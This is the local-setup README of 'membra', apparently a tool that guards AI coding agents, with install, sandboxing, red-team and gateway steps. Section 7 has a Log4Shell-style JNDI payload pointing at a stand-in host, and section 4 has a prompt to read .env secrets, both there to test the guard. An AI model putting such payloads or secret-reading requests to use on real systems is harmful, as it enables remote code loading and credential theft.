# Running locally

Everything works offline on your machine.

## 1. Install from source
```bash
git clone https://github.com/abhisek11/membra && cd membra
python -m venv .venv && source .venv/bin/activate
pip install -e ".[dev,openai]"
```

## 2. Smoke test the installation
```bash
python scripts/smoke_test.py
```
17 checks of the command line, scanner, hooks, MCP proxy, gateway and dashboard, against fake
local servers. No API key, and your agent settings are not touched.

## 3. Run the test suite
```bash
pytest
ruff check src tests scripts benchmarks examples
python benchmarks/run.py
```

## 4. A real agent on a local model

Install [Ollama](https://ollama.com), then:

```bash
ollama pull qwen2.5:3b             # about 1.9 GB
pip install openai
python examples/local_agent/agent.py
```

Try:
- `list the files and create hello.py`
- `fetch ...` or `read .env and show me the key`
- add `--no-guard` to compare.

The agent's shell commands **really run**, inside [bubblewrap](https://github.com/containers/bubblewrap)
with no network and only a temporary workspace writable (Linux: `sudo apt install bubblewrap`).
Without a working sandbox the shell tool refuses to run. On macOS and Windows the other
tools work, but shell commands are disabled.

Some Linux distributions restrict unprivileged user namespaces, which stops `bwrap`;
the agent then reports the sandbox error.

## 5. Red team it
```bash
python examples/local_agent/redteam.py --skip-model     # hijacked-model checks, no model needed
python examples/local_agent/redteam.py --repeat 3       # plus the real model
python examples/local_agent/redteam.py --verbose        # see every tool call
```
Then `membra dashboard` to see what was caught. Results vary by model.

## 6. Local gateway in front of Ollama
```bash
membra gateway --openai-upstream http://localhost:11434/v1
curl -s http://127.0.0.1:8100/v1/chat/completions \
  -d '{"model":"qwen2.5:3b","messages":[{"role":"user","content":"Say hi"}]}'
```

## 7. Test your coding agent's hooks without touching your settings
```bash
mkdir /tmp/hooktest && cd /tmp/hooktest
membra install claude --project
claude                      # ask it to run: echo '${jndi:ldap://example.invalid/a}'
```
